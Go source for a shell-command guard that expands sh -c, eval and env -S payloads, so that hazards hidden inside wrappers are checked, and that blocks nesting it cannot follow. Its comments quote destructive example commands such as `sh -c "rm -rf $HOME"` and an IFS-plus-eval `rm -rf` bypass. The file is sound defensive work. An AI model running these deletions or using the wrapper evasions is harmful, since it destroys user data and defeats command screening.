package guard

import (
	"path"
	"slices"
	"strings"
)

// The execute-a-string wrapper family carries a command as a DATA argument that
// the tokenizer leaves as one opaque token: `sh -c '<payload>'`, `bash -lc
// "<payload>"`, `eval '<payload>'`, and GNU `env -S<value>` (which re-splits the
// value and runs it). A hazard hidden in that payload never reached a matcher, so
// every blocker was one wrapper away from a silent bypass (iss-200).
//
// expandPayloads closes the family. It runs ONCE per Check, over the top-level
// segments, and returns the segments the entry matchers see — the originals plus
// every inspectable payload's segments — together with any synthetic verdicts for
// payloads the guard could not (or chose not to) read. Doing the expansion here,
// not inside a per-entry callee, is load-bearing: a per-entry splice-and-restart
// is what made an earlier attempt quadratic (a DoS on the very hook meant to gate
// the command). Cost here is O(line x maxPayloadDepth).

const (
	// maxPayloadDepth bounds how many execute-a-string layers deep the guard
	// follows. Within the budget the posture applies; PAST it the guard has lost
	// the thread — it cannot see whether a hazard hides deeper — so a family
	// member found past the budget is fail-closed: BLOCK, regardless of the outer
	// wrapper's family. Deep execute-a-string nesting is itself the red flag.
	maxPayloadDepth = 2

	// syntheticEntryID is the reserved id for a verdict with no registry entry:
	// the uninspectable/fail-closed cases the Pattern language cannot express
	// ("the value contains a backslash"). No registry entry may claim this id, and
	// it must never be used to index Registry.Entries.
	syntheticEntryID = "execute-string-uninspectable"

	familyEnvS  = "env -S"
	familyShell = "sh -c"

	// interpreterStreamEntryID is the reserved id a shell reading its script
	// from a stream is refused under (readsScriptFromStdin). No registry entry
	// may claim it.
	interpreterStreamEntryID = "interpreter-reads-stream"

	familyInterpreterStream = "interpreter stream"

	// ifsSplitEntryID is the reserved id an unquoted fixed output is refused
	// under on a command line that names IFS (ifsSplitSignal). No registry
	// entry may claim it.
	ifsSplitEntryID = "ifs-split-unread"
)

// payloadSignal is a synthetic verdict raised for a payload with no registry
// entry. It carries the family and the plain-language reason/remedy the report is
// built from. The raw payload is deliberately NOT carried: nothing reads it yet,
// and the later host-delegated interpretation adds the field when it adds a
// reader (wired-or-it-isn't-done).
type payloadSignal struct {
	// id is the reserved entry id the verdict is reported under. Empty means
	// syntheticEntryID — the execute-a-string family's own voice. Tier 2 sets it to
	// speculativeEntryID, because adr-42 decision 2 requires a reader to be able to
	// tell a speculative verdict from a literal one.
	id        string
	verdict   Verdict
	family    string
	reason    string
	successor string
	// also names the entries a verdict carried out of a script tripped there
	// (script.go), listed in Matches beside the signal's own id.
	also []string
	// fromRead marks a verdict of the script reading itself — a write the
	// guard cannot place, a file it cannot read, a spent budget — which a
	// script's reading carries out whatever its tier (script.go).
	fromRead bool
	// guessed marks a verdict that rests on a guess at a program nothing
	// fixes, for scriptSignals to read.
	guessed bool
	// deeper is the string a guessed reading did not follow, which a
	// script's reading matches once (spellsHazard).
	deeper string
	// unreadProgram marks the hold on a program that is unread output.
	unreadProgram bool
	// last marks a hold on what the guard did not read at all, which speaks
	// for its pool only where no other entry-less verdict does: one that names
	// what it read tells more.
	last bool
}

// guess marks a signal raised for ref's string as resting on a guess where
// the reading of ref does, and keeps the string for a script's reading to
// match.
func (s *payloadSignal) guess(ref payloadRef) {
	if ref.guessed {
		s.guessed = true
		s.deeper = strings.Join(append([]string{ref.payload}, ref.trailing...), " ")
	}
}

// entryID is the id this signal is reported under.
func (s payloadSignal) entryID() string {
	if s.id == "" {
		return syntheticEntryID
	}
	return s.id
}

// expandPayloads expands every execute-a-string payload in segs once, appending
// each inspectable payload's segments in a disjoint chain range, and collecting a
// synthetic signal for each uninspectable or fail-closed payload. depth is the
// layer segs themselves sit at: 0 for a command line, more for a script the
// line runs (script.go), which shares the one depth budget.
//
// Each appended segment records the command that carried it (segment.carrier)
// and its depth, and takes its carrier's end, so a reading of the text names
// the line the carrier stands on.
func expandPayloads(segs []segment, depth int) ([]segment, []payloadSignal) {
	for i := range segs {
		segs[i].depth = depth
	}
	marks := judgementOf(segs)
	out := append([]segment(nil), segs...)
	var signals []payloadSignal

	// chainMax is the running maximum chain number across everything appended so
	// far. Each payload's fresh tokenize numbers its chains from 0, so a naive
	// append would collide indices and let an `after_cd` pattern false-fire across
	// a payload boundary; offsetting by chainMax+1 gives every payload a disjoint
	// range while preserving its own internal chain structure.
	chainMax := 0
	for _, s := range segs {
		if s.chain > chainMax {
			chainMax = s.chain
		}
	}

	type work struct {
		segs  []segment
		depth int
		// base is the index in out of segs[0].
		base int
	}
	// A line that names IFS reads every word whose fields rest on the
	// default IFS as past its bound (capIFSSplits), before any string is
	// paired with the words it was written from, so the string's words are
	// read past it too (`IFS=x; eval rm -rf ${U:-x/x}`).
	ifsNamed := namesIFS(segs)
	if ifsNamed {
		capIFSSplits(segs)
	}
	queue := []work{{segs: segs, depth: depth}}
	budget := &carriedBudget{}
	var names *nameTable
	if len(segs) > 0 {
		names = segs[0].names
	}
	for len(queue) > 0 {
		item := queue[0]
		queue = queue[1:]
		if names != nil && item.base > 0 {
			bindNames(item.segs, names)
			names.collect(item.segs)
		}
		// A value the text assigns before it uses it is read in place
		// (carried.go): each such command is read once more with the value
		// in its words, as another reading of it, and a command whose words
		// hold a value's output passes that output on (segment.carries).
		budget.grant(item.segs)
		for _, s := range item.segs {
			if !budget.suppliedHeld && xargsRunsInput(s) {
				budget.suppliedHeld = true
			}
			if !budget.rebound && rebindsProgram(s) {
				budget.rebound = true
			}
		}
		carried, carriedSigs := carriedReadings(item.segs, budget)
		signals = append(signals, carriedSigs...)
		// The records go to the copy of each command in out, and to its
		// copy in the tokenize call that emitted it, which a run another
		// command of that call names reads (segment.home): a substitution
		// in a here-document body or a double-quoted word is its own call.
		for k := range item.segs {
			s := item.segs[k]
			out[item.base+k].carries, out[item.base+k].processSearch = s.carries, s.processSearch
			out[item.base+k].fetched = s.fetched
			out[item.base+k].runsFetched, out[item.base+k].fetchedByGuess = s.runsFetched, s.fetchedByGuess
			if s.home != nil && s.at < len(s.home.segs) {
				h := &s.home.segs[s.at]
				h.carries, h.processSearch, h.fetched = s.carries, s.processSearch, s.fetched
				h.runsFetched, h.fetchedByGuess = s.runsFetched, s.fetchedByGuess
			}
		}
		for k, s := range item.segs {
			// A word that is an unquoted `$(cat <<'EOF' … EOF)` runs the
			// words its document splits into. That command is read at this
			// layer, in this chain, as the segment it makes, and any payload
			// it carries is followed from there; the words hold no literal of
			// their own, so the reading does not repeat.
			if fs, ok := fixedOutputSegment(s); ok {
				fs.carrier, fs.depth, fs.end = item.base+k+1, item.depth, s.end
				out = append(out, fs)
				queue = append(queue, work{segs: []segment{fs}, depth: item.depth, base: len(out) - 1})
			}
			for _, d := range carried[k] {
				d.carrier, d.depth, d.end = item.base+k+1, item.depth, s.end
				d.fetchedIn, d.names = s.before, names
				out = append(out, d)
				queue = append(queue, work{segs: []segment{d}, depth: item.depth, base: len(out) - 1})
			}
			// What reaches the commands of a string s runs is read once per
			// segment, however many strings it carries (payloadInput).
			var stdin, args []feed
			inputRead := false
			refs := payloadRefsOf(payloadView(s))
			named, leadNamed, leadAdds := namedPayloads(s, refs)
			for r, ref := range refs {
				kind, fam, payload, trailing := ref.kind, ref.family, ref.payload, ref.trailing
				// Past the depth budget the guard cannot follow the nesting, so a
				// family member here is fail-closed regardless of family.
				if item.depth+1 > maxPayloadDepth {
					sig := depthBlockSignal(fam)
					sig.guess(ref)
					signals = append(signals, sig)
					continue
				}

				var psegs []segment
				switch kind {
				case kindEnvS:
					toks, inspectable := envInspect(payload, trailing)
					if !inspectable {
						sig := envSpecialBlockSignal()
						sig.guess(ref)
						signals = append(signals, sig)
						continue
					}
					psegs = []segment{{tokens: toks, read: s.read}}
				case kindShell:
					sig, pseg, inspectable := shellInspect(payload)
					marks.read(payload, pseg)
					if !inspectable {
						signals = append(signals, sig)
					}
					if len(pseg) == 0 {
						continue
					}
					psegs = pseg
					spellPayload(psegs, named[r], leadNamed(r), leadAdds)
					// Read after the spelling, which marks the values the
					// enclosing shell puts into a double-quoted string.
					if ref.shellC && deletesFromVariables(psegs) {
						signals = append(signals, shellCDeleteSignal())
					}
				case kindShellWarn:
					signals = append(signals, shellUnresolvedSignal())
					continue
				case kindExecString:
					// The payload is shell grammar (see execstring.go on how large a
					// claim that is), so it is inspected exactly as a shell payload is —
					// the same substitution and pipe-into-interpreter fail-safes apply.
					sig, pseg, inspectable := shellInspect(payload)
					marks.read(payload, pseg)
					if !inspectable {
						signals = append(signals, sig)
					}
					if len(pseg) == 0 {
						continue
					}
					psegs = pseg
					spellPayload(psegs, named[r], leadNamed(r), leadAdds)
				case kindExecStringWarn:
					signals = append(signals, execStringWarnSignal(fam))
					continue
				}

				// Offset the payload's chains into a fresh disjoint range and append.
				// Each command of the string is handed what reaches it from the
				// command that runs it (segment.stdinIn, segment.argsIn), and the
				// string is filed under that command, so a run holding it holds
				// the string's commands too (segList.payloads).
				if !inputRead {
					stdin, args = payloadInput(s)
					inputRead = true
				}
				offset := chainMax + 1
				for i := range psegs {
					psegs[i].chain += offset
					if psegs[i].chain > chainMax {
						chainMax = psegs[i].chain
					}
					// A command in a group of the string also reads what was
					// piped into that group (tokenizeAt's groupIn).
					if len(psegs[i].stdinIn) == 0 {
						psegs[i].stdinIn = stdin
					} else {
						psegs[i].stdinIn = append(append([]feed(nil), psegs[i].stdinIn...), stdin...)
					}
					psegs[i].argsIn = args
					// The string runs after what fetched before its carrier.
					psegs[i].fetchedIn = s.fetched
					psegs[i].carrier, psegs[i].depth, psegs[i].end = item.base+k+1, item.depth+1, s.end
					if kind != kindEnvS {
						psegs[i].carriedText = payload
					}
				}
				if s.home != nil {
					s.home.addPayload(s.at, psegs)
				}
				base := len(out)
				out = append(out, psegs...)
				switch {
				case ifsNamed:
					capIFSSplits(psegs)
				case namesIFS(psegs):
					ifsNamed = true
					capIFSSplits(out)
				}
				queue = append(queue, work{segs: psegs, depth: item.depth + 1, base: base})
			}
		}
	}
	if splitAfterIFS(out) {
		signals = append(signals, ifsSplitSignal())
	}
	// The holds on a program or a command string the guard did not read
	// (payloadSignal.last).
	if budget.programHeld {
		sig := unreadProgramSignal()
		sig.guessed = !budget.programUnquoted && !budget.programFetched
		signals = append(signals, sig)
	}
	if budget.suppliedHeld {
		signals = append(signals, suppliedStringSignal())
	}
	if budget.rebound {
		signals = append(signals, reboundSignal())
	}
	return out, signals
}

// payloadView is s with each word that holds only variables, and stands
// where no command can sit, spelled with varMark where each value goes
// (segment.variable): the shell that runs a string handed to it gets the
// value the enclosing shell put in, and the payload reading takes the mark
// for that value, where `--\x01` is a flag of unknown name and the mark alone
// a program name or an operand, as at the top level. The mark is not text, so
// the string's own quoting applies to the value, as bash applies it: `'--$X'`
// and `\$X` in a string are the flag the value spells, not the literal `$X`
// (review-drainG3 finding 1). A value that holds shell syntax is not read:
// that is the gap shellRawUninspectable keeps open for a bare `$VAR` rather
// than warn on every string that holds one, and `eval "$X"` reads as a
// program named by a variable (iss-2609251824244354). A word where a command
// can sit keeps its unknownMark, so the name it can be is read by every
// family.
func payloadView(s segment) segment {
	if len(s.variable) == 0 {
		return s
	}
	at := map[int]bool{}
	for _, a := range arrivalsOf(s) {
		at[a.idx] = true
	}
	var toks []string
	for i, text := range s.variable {
		if text == "" || at[i] {
			continue
		}
		if toks == nil {
			toks = append([]string(nil), s.tokens...)
		}
		toks[i] = text
	}
	if toks == nil {
		return s
	}
	v := s
	v.tokens = toks
	return v
}

// namedPayloads returns, parallel to refs, the texts of each string as the
// line wrote its variables (segment.spelled), none where it is no other text
// or cannot be paired: payloadView hands a string the mark of each value the
// enclosing shell put in it, which reads as an unknown word with no name, so
// `sh -c "rm -rf $HOME"` holds a mark where `$HOME` was written. A word's
// spelling is a set (`${DIR:-$HOME}` is `${DIR}` and `$HOME`), so the string
// is written out once for each text (spelledViews), and each reading is
// paired on its own. Only the arg_values compare reads what spellPayload
// takes from them; every reading of the string reads the marks
// (iss-2609290321312087). The words are paired by payloadsOf's own order, and
// a pair whose kind or family differs is not paired.
//
// lead is the same, written with segment.leadFrom's words spelled by
// leadSpelling, for the varLead spellPayload takes alone, and nil where no
// word has one. It is a function, asked only for a string whose reading
// leads, so a string no reading leads in is not written out again, unless
// adds: a word of s holds a site that can print the empty text, which only
// lead's readings can lead with.
func namedPayloads(s segment, refs []payloadRef) (named [][]string, lead func(r int) func() []string, adds bool) {
	none := func(int) func() []string { return nil }
	if len(refs) == 0 {
		return nil, none, false
	}
	named = writtenPayloads(spelledViews(s), refs)
	if len(s.leadFrom) == 0 {
		return named, none, false
	}
	for _, src := range s.leadFrom {
		adds = adds || emptyOpensPath(src.word, src.sites)
	}
	var leads [][]string
	asked := false
	all := func() [][]string {
		if asked {
			return leads
		}
		asked = true
		ls := s
		ls.spelled = map[int][]string{}
		for i, texts := range s.spelled {
			ls.spelled[i] = texts
			if src, ok := s.leadFrom[i]; ok && !capped(texts) {
				ls.spelled[i] = leadSpelling(src)
			}
		}
		leads = writtenPayloads(spelledViews(ls), refs)
		return leads
	}
	return named, func(r int) func() []string {
		return func() []string { return all()[r] }
	}, adds
}

// writtenPayloads is namedPayloads for the views given.
func writtenPayloads(views []segment, refs []payloadRef) [][]string {
	named := make([][]string, len(refs))
	for _, v := range views {
		nrefs := payloadRefsOf(v)
		if len(nrefs) != len(refs) {
			continue
		}
		for r, ref := range refs {
			if n := nrefs[r]; n.kind == ref.kind && n.family == ref.family && n.payload != ref.payload {
				named[r] = appendText(named[r], n.payload)
			}
		}
	}
	return named
}

// spelledViews is payloadView with each word the line wrote with a known
// variable spelled as the line wrote it (segment.spelled) instead of with
// varMark, where payloadView spells it; a variable whose text is not known
// stays varMark. A word's spelling is a set, so there is one view for each
// place in the largest set, and view k writes each word's k-th text (its last
// where it has fewer): every text of every word is written in some view, and
// the views number at most maxSpellings. nil when no word changes.
func spelledViews(s segment) []segment {
	if len(s.spelled) == 0 {
		return nil
	}
	v := payloadView(s)
	written := map[int][]string{}
	most := 0
	for i, text := range s.variable {
		// payloadView spelled this word with varMark (text); a word it left,
		// where a command can sit, keeps its unknownMark and is left here too.
		ws, ok := s.spelled[i]
		if !ok || v.tokens[i] != text {
			continue
		}
		var texts []string
		changed := false
		for _, w := range ws {
			w = strings.ReplaceAll(strings.ReplaceAll(w, fieldText, " "), quotedFieldText, fieldText)
			w = strings.ReplaceAll(w, unknownText, varText)
			changed = changed || w != text
			texts = append(texts, w)
		}
		if !changed {
			continue
		}
		written[i] = texts
		most = max(most, len(texts))
	}
	if most == 0 {
		return nil
	}
	views := make([]segment, most)
	for k := range views {
		toks := append([]string(nil), v.tokens...)
		for i, texts := range written {
			toks[i] = texts[min(k, len(texts)-1)]
		}
		views[k] = v
		views[k].tokens = toks
	}
	return views
}

// spellPayload reads each string named, the same string as the one psegs
// were read from with its variables written out (namedPayloads), and gives
// each word of psegs that holds a variable the texts of the word at the same
// place of each: its own segment.spelled, or its text where the string quotes
// the name (`sh -c "rm -rf '$HOME'"`). A word is paired only when both
// readings have the same segments and words, and the word read from named has
// the mark-view word's known text in the same order around it (fitsWritten);
// a word no reading pairs keeps the spelling it has, which names no variable.
// A word paired with more than maxSpellings texts, or with a text past a
// bound, is spellCapped. A paired word also takes its segment.varLead from
// the readings it was paired with, any one of which opening a path with a
// variable that can be empty marks it: the mark-view word holds the value's
// mark, whose name it no longer has (opensUnguardedPath). Where one of named
// leads and lead, when not nil, has readings — the string written with each
// guarded value as its guard (leadSpelling) — the leads are taken from those
// instead: they differ only where a guard keeps a value from being empty,
// which can take a lead away, and, where adds is set, where a site prints
// the empty text, which can add one (emptyLead), so lead is asked even when
// no named reading leads. Nothing else of psegs is changed.
func spellPayload(psegs []segment, named []string, lead func() []string, adds bool) {
	paired := make([]map[int][]string, len(psegs))
	leads := make([]map[int]bool, len(psegs))
	// pair calls fn for each word of psegs the string nm's reading pairs,
	// with that reading's segment and the word's texts in it.
	pair := func(nm string, fn func(i, j int, n segment, ws []string)) {
		nsegs, err := tokenize(nm)
		if err != nil || len(nsegs) != len(psegs) {
			return
		}
		for i := range psegs {
			m, n := psegs[i], nsegs[i]
			if len(m.spelled) == 0 || len(m.tokens) != len(n.tokens) {
				continue
			}
			for j := range m.spelled {
				if !isUnknown(m.tokens[j]) {
					// A word spelled with no variable's mark (`$!`, addBang)
					// keeps the spelling its own reading gave it.
					continue
				}
				ws, ok := n.spelled[j]
				if !ok {
					if isUnknown(n.tokens[j]) {
						continue
					}
					ws = []string{n.tokens[j]}
				}
				// A text can run across a brace the string holds as text:
				// `${X:-\${Y}}` prints `${Y` before the word's own `}`, so the
				// reading's `${Y}/y` marks the brace as the variable's, and
				// only its written text fits the string's word.
				if !fitsWritten(m.tokens[j], n.tokens[j]) &&
					!slices.ContainsFunc(ws, func(w string) bool { return fitsWritten(m.tokens[j], w) }) {
					continue
				}
				fn(i, j, n, ws)
			}
		}
	}
	markLead := func(i, j int, n segment, _ []string) {
		if leads[i] == nil {
			leads[i] = map[int]bool{}
		}
		leads[i][j] = leads[i][j] || n.varLead[j]
	}
	for _, nm := range named {
		pair(nm, func(i, j int, n segment, ws []string) {
			markLead(i, j, n, ws)
			for _, w := range ws {
				if fitsWritten(psegs[i].tokens[j], w) {
					if paired[i] == nil {
						paired[i] = map[int][]string{}
					}
					paired[i][j] = appendText(paired[i][j], w)
				}
			}
		})
	}
	if lead != nil && (adds || anyLead(leads)) {
		if ls := lead(); len(ls) > 0 {
			// A word no guarded reading pairs keeps the lead named gave it.
			named := leads
			leads = make([]map[int]bool, len(psegs))
			for _, nm := range ls {
				pair(nm, markLead)
			}
			for i, words := range named {
				for j, lead := range words {
					if _, ok := leads[i][j]; ok {
						continue
					}
					if leads[i] == nil {
						leads[i] = map[int]bool{}
					}
					leads[i][j] = lead
				}
			}
		}
	}
	for i, words := range paired {
		for j, texts := range words {
			if capped(texts) || len(texts) > maxSpellings {
				texts = []string{spellCapped}
			}
			psegs[i].spelled[j] = texts
		}
	}
	for i, words := range leads {
		for j, lead := range words {
			switch {
			case lead && psegs[i].varLead == nil:
				psegs[i].varLead = map[int]bool{j: true}
			case lead:
				psegs[i].varLead[j] = true
			default:
				delete(psegs[i].varLead, j)
			}
		}
	}
}

// anyLead reports whether any word of leads is marked.
func anyLead(leads []map[int]bool) bool {
	for _, words := range leads {
		for _, lead := range words {
			if lead {
				return true
			}
		}
	}
	return false
}

// fitsWritten reports whether word, read from a string's named text, can be
// marked, read from its mark view, at the same place: marked's known text,
// split at its marks, stands in word in the same order, the first part
// leading and the last trailing.
func fitsWritten(marked, word string) bool {
	parts := strings.Split(marked, unknownText)
	if len(parts) == 1 {
		return marked == word
	}
	if !strings.HasPrefix(word, parts[0]) {
		return false
	}
	rest := word[len(parts[0]):]
	for _, p := range parts[1 : len(parts)-1] {
		k := strings.Index(rest, p)
		if k < 0 {
			return false
		}
		rest = rest[k+len(p):]
	}
	return strings.HasSuffix(rest, parts[len(parts)-1])
}

// payloadInput returns what reaches the commands of a command string s runs:
// the standard input the running shell passes on — its pipe, what its
// here-strings, here-documents and redirected process substitutions print, and
// whatever reached s itself — and, as their arguments, the input of an xargs
// that runs the shell, which xargs replaces into the string (`-I{}`) or
// appends as its positional parameters, and what the substitutions in s's own
// words print: the string's positional parameters (`sh -c 'kill "$1"' _
// "$(pgrep make)"`), or the string itself (`sh -c "kill $(pgrep make)"`,
// iss-2609270036253187). Which of the string's commands reads it is not
// modelled: every one of them is read as handed it.
func payloadInput(s segment) (stdin, args []feed) {
	if s.piped.list != nil {
		stdin = append(stdin, s.piped)
	}
	stdin = append(stdin, s.stdinIn...)
	stdin = append(stdin, redirectedInput(s)...)
	stdin = append(stdin, s.carries...)
	args = newArgsReader(s).before(len(s.tokens))
	return stdin, append(args, wordFeeds(s, func(int) bool { return true })...)
}

// redirectedInput returns the commands whose output s reads on its standard
// input through a redirect, as one run of its list: a here-string's word (the
// tokenizer keeps the operator as a word, and its text glued to it or as the
// word after it) and a process substitution. The `<` that redirects a process
// substitution is not kept, so one handed to s as an operand reads the same;
// it hands the same output to whatever opens its path, and is read as input
// all the same. nil when no redirect carries a command's output. The runs are
// held as one (wordFeeds), as argsReader holds a segment's words.
func redirectedInput(s segment) []feed {
	return wordFeeds(s, func(i int) bool {
		tok := s.tokens[i]
		return strings.HasPrefix(tok, "<<<") || strings.Contains(tok, procSubOperand) || (i > 0 && s.tokens[i-1] == "<<<")
	})
}

// wordFeeds returns the commands whose output the words of s that keep holds,
// as one run of its list: every command the tokenizer emitted while it read
// s's words is a substitution in one of them, in word order, so the covering
// run stays one feed however many words carry one. nil when none does.
func wordFeeds(s segment, keep func(int) bool) []feed {
	if len(s.feeds) == 0 {
		return nil
	}
	var run feed
	var rest []feed
	add := func(i int) {
		for _, f := range s.feeds[i] {
			switch {
			case run.list == nil:
				run = f
			case f.list == run.list:
				run.lo, run.hi = min(run.lo, f.lo), max(run.hi, f.hi)
			default:
				// Not reached: a word's feeds name its own tokenize call. Kept
				// whole rather than dropped, should that ever change.
				rest = append(rest, f)
			}
		}
	}
	for i := range s.tokens {
		tally(1)
		if keep(i) {
			add(i)
		}
	}
	if run.list == nil {
		return rest
	}
	return append(rest, run)
}

// namesIFS reports whether segs name IFS, as splitAfterIFS and
// capIFSSplits read a naming: any word that holds the name once its quotes
// are read (`IFS=x`, `declare "I"'FS=x'`, `declare $'\x49FS=x'`), a text
// the tokenizer read that holds the name or assigns through a target
// holding an expansion (segment.namesIFSInText, targetsAnExpansion), an
// expansion standing as a name a builtin assigns (`printf -v "$n" x`,
// `read $v`, `declare $(cmd)=x`): namingCommands' operands, wherever they
// stand in the command, and the word after `printf -v` or `wait -p`, and a
// nameref's declaration (`declare -n r=$x`, `local -n r`), whose value is
// the name any later plain assignment to it sets. The builtin reading
// refuses on the side of a name: `read -p "$prompt" f` counts too.
func namesIFS(segs []segment) bool {
	for _, s := range segs {
		if s.namesIFSInText {
			return true
		}
		naming, target, decl := false, false, false
		flag := ""
		for _, tok := range s.tokens {
			tally(len(tok))
			if strings.Contains(tok, "IFS") {
				return true
			}
			if nameMarked(tok) && (naming || target || flag != "" && strings.HasPrefix(tok, flag)) {
				return true
			}
			target = flag != "" && tok == flag
			if decl && len(tok) > 1 && tok[0] == '-' && strings.IndexByte(tok, 'n') > 0 {
				return true
			}
			if namingCommands[tok] {
				naming, decl = true, declarations[tok]
			}
			if f, ok := targetFlags[tok]; ok {
				flag = f
			}
		}
	}
	return false
}

// namingCommands are the builtins that assign a variable each name they are
// handed names: a declaration (`export ${I}FS=x`), `read`, `mapfile` and
// `readarray`, `getopts`'s name, and `let`'s expressions.
var namingCommands = map[string]bool{
	"export": true, "declare": true, "typeset": true, "readonly": true, "local": true,
	"read": true, "mapfile": true, "readarray": true, "getopts": true, "let": true,
}

// declarations are the builtins whose `-n` declares a nameref.
var declarations = map[string]bool{"declare": true, "typeset": true, "local": true}

// targetFlags names, per builtin, the flag whose word assigns the variable
// it names: `printf -v NAME`, and bash 5.1's `wait -p NAME`.
var targetFlags = map[string]string{"printf": "-v", "wait": "-p"}

// nameMarked reports whether the name tok would assign holds an
// expansion's mark: its text before the first `=`, or all of it where it
// has none. `PATH=$HOME/bin` names PATH, which the line spells.
func nameMarked(tok string) bool {
	if eq := strings.IndexByte(tok, '='); eq >= 0 {
		tok = tok[:eq]
	}
	return strings.IndexByte(tok, unknownMark) >= 0 || strings.IndexByte(tok, varMark) >= 0
}

// targetsAnExpansion reports whether text assigns through a target that
// holds an expansion, read lexically over the raw text of one layer,
// quotes, arithmetic bodies, subscripts and here-documents included. bash
// sets the variable a target's VALUE names, so a target holding an
// expansion (`$name`, `${…}` with its case changes and transforms, `$(…)`,
// `$((…))`, `$[…]`, a backtick substitution, or a mark a payload carries)
// can name IFS whatever the line writes beside it: `(( ${a}${b} = 1 ))`
// with a=I and b=FS sets IFS (reverify4-guardSet finding 1). The rule reads
// the target, never its bytes.
//
// A target is the word that stands before an assignment operator (`=`,
// `+=`, `-=`, `*=`, `/=`, `%=`, `<<=`, `>>=`, `&=`, `^=`, `|=`, and a
// parameter expansion's `:=`), or beside a `++` or `--`; its name part
// leaves out a subscript (`a[$i]=x` names a), while the subscript's own
// body is read as arithmetic. Every place bash assigns through such an
// operator is one of these shapes: an assignment word (a declaration's or
// env's operand included), an eval'd string, every arithmetic body
// (`((…))`, `$((…))`, `$[…]`, a for header, a subscript, a substring
// offset, `[[ -eq ]]`), a string an arithmetic context later reads (let's
// operand, an integer's value, a variable an arithmetic reference
// evaluates), and `${!x:=…}`, whose target is the name x holds. Arithmetic
// takes the operator spaced, so a blank between target and operator is
// read through, except where bash cannot be assigning:
//   - a lone `=` whose target follows a test's word (`[`, `[[`, `test`,
//     `-a`, `-o`, `&&`, `||`, `\(`) outside an arithmetic body is the
//     test's comparison (`[ $a = b ]`); arithmetic refuses an assignment
//     after any of those words;
//   - a `--` that begins a word outside an arithmetic body is a flag
//     (`git log --$fmt`), and a spaced `--` a blank follows there ends a
//     command's options (`git checkout $b -- f`).
//
// The builtins that take a name as a whole operand (`read "$x"`,
// `printf -v "$x"`, a nameref's declaration) are read over the words
// (namesIFS). What it does not read is an operator the line does not write:
// a value built from expansions that an arithmetic context evaluates
// (`y=$a$b; : $((y))` with b holding `=1`), a command's output
// (`x=$(cmd); : $((x))`), and, by the second exception, a decrement written
// as its own word in such a string (`n="1 + --$x"` for an integer n).
func targetsAnExpansion(text string) bool {
	tally(len(text))
	type level struct {
		closer  byte // the byte that closes the level; 0 at the top
		exp     bool // an expansion: closing it adds one to the enclosing target
		sub     bool // a subscript: closing it leaves the enclosing target as it was
		arith   bool // an arithmetic body, where an operator takes its target spaced
		run     bool // a target is being read
		runExp  bool // its name part holds an expansion
		prev    bool // a blank ended a target, and nothing else has come since
		prevExp bool
		pre     bool // a `++` or `--` stands before the next target
		chunk   int  // where the blank-delimited word being read began; -1 between words
		words   [2]string
	}
	stack := []level{{chunk: -1}}
	// pending counts the open levels per closer, so a closer none is open
	// for costs nothing and the scan stays linear.
	var pending [4]int
	slot := func(c byte) int { return strings.IndexByte("})]`", c) }
	push := func(lv level) {
		lv.chunk = -1
		stack = append(stack, lv)
		pending[slot(lv.closer)]++
	}
	end := func(l *level) {
		l.run, l.runExp, l.prev, l.prevExp, l.pre = false, false, false, false, false
	}
	word := func(l *level) {
		if !l.run {
			l.run, l.runExp, l.prev = true, false, false
		}
	}
	expand := func(l *level) bool {
		word(l)
		l.runExp = true
		return l.pre
	}
	// closeAt closes the innermost open c, and reports whether it was open
	// and whether the expansion it closes completes a target a `++` or `--`
	// stands before.
	closeAt := func(c byte) (open, hit bool) {
		if pending[slot(c)] == 0 {
			return false, false
		}
		k := len(stack) - 1
		for stack[k].closer != c {
			pending[slot(stack[k].closer)]--
			k--
		}
		pending[slot(c)]--
		lv := stack[k]
		stack = stack[:k]
		out := &stack[k-1]
		switch {
		case lv.exp:
			return true, expand(out)
		case !lv.sub:
			end(out)
		}
		return true, false
	}
	for i := 0; i < len(text); i++ {
		l := &stack[len(stack)-1]
		c := text[i]
		if isBlank(c) {
			if l.run {
				l.prev, l.prevExp = true, l.runExp
				l.run, l.runExp, l.pre = false, false, false
			}
			if l.chunk >= 0 {
				l.words[0], l.words[1] = l.words[1], text[l.chunk:i]
				l.chunk = -1
			}
			continue
		}
		if l.chunk < 0 {
			l.chunk = i
		}
		switch {
		case c == '\\':
			word(l)
			i++
		case c == '"' || c == '\'':
			// A quote is part of the word it stands in.
		case c == unknownMark || c == varMark:
			if expand(l) {
				return true
			}
		case c == '`':
			open, hit := closeAt('`')
			if hit {
				return true
			}
			if !open {
				push(level{closer: '`', exp: true})
			}
		case c == '$' && i+1 < len(text):
			switch n := text[i+1]; {
			case n == '(' && i+2 < len(text) && text[i+2] == '(':
				push(level{closer: ')', exp: true, arith: true})
				push(level{closer: ')', arith: true})
				i += 2
			case n == '(':
				push(level{closer: ')', exp: true})
				i++
			case n == '{':
				lv := level{closer: '}', exp: true, arith: true}
				if i+2 < len(text) && text[i+2] == '!' {
					// `${!x:=1}` assigns the name x holds.
					lv.run, lv.runExp = true, true
					i++
				}
				push(lv)
				i++
			case n == '[':
				push(level{closer: ']', exp: true, arith: true})
				i++
			case isNameByte(n) || strings.IndexByte("@*#?$!-", n) >= 0:
				if expand(l) {
					return true
				}
				i++
			default:
				word(l)
			}
		case c == '(':
			arith := l.arith
			end(l)
			if !arith && i+1 < len(text) && text[i+1] == '(' {
				push(level{closer: ')', arith: true})
				i++
				arith = true
			}
			push(level{closer: ')', arith: arith})
		case c == '{':
			arith := l.arith
			end(l)
			push(level{closer: '}', arith: arith})
		case c == '[':
			if l.run {
				push(level{closer: ']', sub: true, arith: true})
			} else {
				end(l)
			}
		case c == ')' || c == '}' || c == ']':
			open, hit := closeAt(c)
			if hit {
				return true
			}
			if !open {
				end(l)
			}
		case isNameByte(c):
			word(l)
		case strings.IndexByte("=+-*/%&|^<>!:", c) >= 0:
			kind, n := operatorAt(text, i)
			spaced := !l.run && l.prev
			target := l.run && l.runExp || spaced && l.prevExp
			switch kind {
			case opAssign:
				test := c == '=' && spaced && !l.arith && (i+1 == len(text) || isBlank(text[i+1])) &&
					testWords[strings.TrimLeft(l.words[0], `$'"\`)]
				if target && !test {
					return true
				}
				end(l)
			case opStep:
				options := !l.arith && c == '-' && spaced && i+2 < len(text) && isBlank(text[i+2])
				if target && !options {
					return true
				}
				flag := !l.arith && c == '-' && l.chunk == i
				end(l)
				l.pre = !flag
			default:
				end(l)
			}
			i += n - 1
		default:
			end(l)
		}
	}
	return false
}

// testCommands are the shell's test commands: `[`, its reserved word `[[`
// and `test`. Each judges its words and runs nothing; a lone `[` is no glob
// to bash, which reads a `[` with no `]` after it in the word as itself, so
// the approver reads it as the program it names (approveShellAt).
var testCommands = map[string]bool{"[": true, "[[": true, "test": true}

